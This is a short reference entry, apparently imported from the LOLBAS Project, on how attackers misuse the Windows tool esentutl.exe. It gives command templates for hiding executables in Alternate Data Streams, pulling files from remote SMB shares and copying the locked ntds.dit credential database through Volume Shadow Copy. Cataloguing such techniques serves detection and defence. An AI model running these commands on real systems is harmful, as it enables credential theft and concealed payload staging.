---
title: "Esentutl.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, copy, download]
---
# Esentutl.exe

Binary for working with Microsoft Joint Engine Technology (JET) database

## How attackers use it
- **Copy** (T1105): Copies the source VBS file to the destination VBS file.
  `esentutl.exe /y {PATH_ABSOLUTE:.source.vbs} /d {PATH_ABSOLUTE:.dest.vbs} /o`
- **ADS** (T1564.004): Copies the source EXE to an Alternate Data Stream (ADS) of the destination file.
  `esentutl.exe /y {PATH_ABSOLUTE:.exe} /d {PATH_ABSOLUTE}:file.exe /o`
- **ADS** (T1564.004): Copies the source Alternate Data Stream (ADS) to the destination EXE.
  `esentutl.exe /y {PATH_ABSOLUTE}:file.exe /d {PATH_ABSOLUTE:.exe} /o`
- **ADS** (T1564.004): Copies the remote source EXE to the destination Alternate Data Stream (ADS) of the destination file.
  `esentutl.exe /y {PATH_SMB:.exe} /d {PATH_ABSOLUTE}:file.exe /o`
- **Download** (T1564.004): Copies the source EXE to the destination EXE file
  `esentutl.exe /y {PATH_SMB:.source.exe} /d {PATH_SMB:.dest.exe} /o`
- **Copy** (T1003.003): Copies a (locked) file using Volume Shadow Copy
  `esentutl.exe /y /vss c:\windows\ntds\ntds.dit /d {PATH_ABSOLUTE:.dit}`

## Normal locations
- `C:\Windows\System32\esentutl.exe`
- `C:\Windows\SysWOW64\esentutl.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
